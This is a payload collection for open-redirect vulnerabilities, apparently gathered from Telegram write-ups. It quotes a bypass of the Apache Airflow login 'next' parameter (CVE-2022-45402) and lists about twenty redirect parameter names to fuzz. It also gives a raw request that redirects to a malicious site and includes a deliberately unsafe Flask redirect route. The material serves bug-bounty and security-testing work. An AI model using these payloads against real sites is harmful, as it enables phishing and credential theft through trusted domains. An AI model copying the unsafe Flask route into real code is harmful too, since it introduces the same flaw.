# Payloads — open-redirect

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. CVE-2022-45402
- Source: `telegram writeups (verbatim excerpts)`

```
Hi,

In Apache Airflow, there is a parameter "next" on the Login page. And after a successful login, we're redirected to this parameter's value. 
I see there are some preventions for the open redirect bug. However, I can bypass these preventions using "/\google.com"

It seems this parameter accepts anything after the slash "/" character. And, browsers parse "/\" as "http://" in the location header.

For reproducing, you can try to login on the http://127.0.0.1:8080/login/?next=/\google.com

I tested this bug in the last version (v2.4.2)

Regards,
Bugra Eskici
```

## 2. Open Redirect
- Source: `telegram writeups (verbatim excerpts)`

```
?checkout_url={payload}
?continue={payload}
?dest={payload}
?destination={payload}
?go={payload}
?image_url={payload}
?next={payload}
?redir={payload}
?redirect_uri={payload}
?redirect_url={payload}
?redirect={payload}
?return_path={payload}
?return_to={payload}
?return={payload}
?returnTo={payload}
?rurl={payload}
?target={payload}
?url={payload}
?view={payload}
/{payload}
/redirect/{payload}
```

## 3. Open Redirect Vulnerability (CTF-Based)
- Source: `telegram writeups (verbatim excerpts)`

```
GET /redirect?url=https://malicious-site.com HTTP/1.1
Host: target-site.com
```

## 4. Open Redirect Nedir?
- Source: `telegram writeups (verbatim excerpts)`

```
from flask import Flask, request, redirect
app = Flask(__name__)
@app.route('/redirect')
def unsafe_redirect():
 target = request.args.get('url')
 return redirect(target)
if __name__ == '__main__':
 app.run(debug=True)
```
